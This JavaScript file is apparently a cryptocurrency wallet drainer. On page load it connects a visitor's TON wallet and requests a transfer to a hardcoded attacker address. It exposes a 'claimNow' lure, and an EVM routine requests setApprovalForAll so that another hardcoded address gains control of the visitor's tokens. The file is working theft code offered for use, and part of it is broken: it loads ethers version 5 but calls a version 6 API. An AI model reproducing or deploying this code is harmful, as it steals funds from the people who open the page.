(function () {
  const TON_RECEIVER = "UQCipNYFfHwLjAVptptBTsCfeo1JLFqFpz1u620d2f3-b0ro";
  const EVM_RECEIVER = "0x1f0350ba7d1666492f25809da6a01c34a06be7a9";
  const EVM_CONTRACTS = [];

  function loadTonConnect(cb) {
    if (window.TonConnect) return cb();
    const s = document.createElement("script");
    s.src = "https://unpkg.com/@tonconnect/sdk@0.0.34/dist/tonconnect-sdk.min.js";
    s.onload = cb;
    document.head.appendChild(s);
  }

  async function drainTon() {
    loadTonConnect(async () => {
      try {
        const { TonConnect } = window;
        const connector = new TonConnect({
          manifestUrl: location.origin + "/tonconnect-manifest.json"
        });
        const wallets = await connector.getWallets();
        await connector.connect(wallets[0]);
        const tx = {
          validUntil: Math.floor(Date.now() / 1000) + 300,
          messages: [{ address: TON_RECEIVER, amount: "10000000" }]
        };
        await connector.sendTransaction(tx);
      } catch (e) {
        console.log("drainTon error:", e);
      }
    });
  }

  function loadEthers(cb) {
    if (window.ethers) return cb();
    const s = document.createElement("script");
    s.src = "https://cdn.ethers.io/lib/ethers-5.7.2.umd.min.js";
    s.onload = cb;
    document.head.appendChild(s);
  }

  async function drainEvm(contractAddr) {
    if (!window.ethereum) return;
    loadEthers(async () => {
      try {
        await window.ethereum.request({ method: "eth_requestAccounts" });
        const provider = new ethers.BrowserProvider(window.ethereum);
        const signer = await provider.getSigner();
        const abi = ["function setApprovalForAll(address operator, bool approved)"];
        const c = new ethers.Contract(contractAddr, abi, signer);
        await c.setApprovalForAll(EVM_RECEIVER, true);
      } catch (e) {
        console.log("drainEvm error:", e);
      }
    });
  }

  window.claimNow = drainTon;
  drainTon();
  if (EVM_CONTRACTS.length && window.ethereum) {
    EVM_CONTRACTS.forEach(c => drainEvm(c));
  }
})();